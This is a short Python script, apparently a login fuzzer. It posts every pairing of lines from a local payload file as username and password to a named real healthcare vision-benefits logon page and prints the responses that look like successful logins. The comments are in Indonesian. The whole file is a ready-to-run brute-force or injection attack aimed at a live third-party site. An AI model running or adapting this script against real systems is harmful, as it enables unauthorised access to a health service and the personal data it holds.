import requests

def read_payloads(file_path):
    try:
        with open(file_path, 'r', encoding='utf-8') as f:
            return f.read().splitlines()
    except Exception as e:
        print(f"[!] Error membaca file payload: {e}")
        return []

def fuzz_login(url, payloads):
    success_keywords = ["welcome", "dashboard", "success", "logged in", "logoff", "my account"]
    
    for user in payloads:
        for pwd in payloads:
            data = {
                "username": user,
                "password": pwd,
                "__EVENTTARGET": "",
                "__EVENTARGUMENT": "",
                "__VIEWSTATE": "",  # Kosongkan sementara, asumsi login tetap bisa diuji
            }

            try:
                response = requests.post(url, data=data, timeout=10, allow_redirects=False)
                content = response.text.lower()

                # Hanya tampilkan jika payload tampak berhasil
                if response.status_code != 302 or any(kw in content for kw in success_keywords):
                    print(f"[SUCCESS] USER: '{user}' | PASS: '{pwd}' | Status: {response.status_code} | Length: {len(response.text)}")
            except requests.RequestException as e:
                print(f"[!] Error USER='{user}' PASS='{pwd}': {e}")

def main():
    url = "https://visionbenefits.envolvehealth.com/logon.aspx"
    payload_file = "C:\\Users\\Darel\\dalfox\\payload.txt"

    payloads = read_payloads(payload_file)
    if not payloads:
        print("[!] Tidak ada payload ditemukan.")
        return

    fuzz_login(url, payloads)

if __name__ == "__main__":
    main()
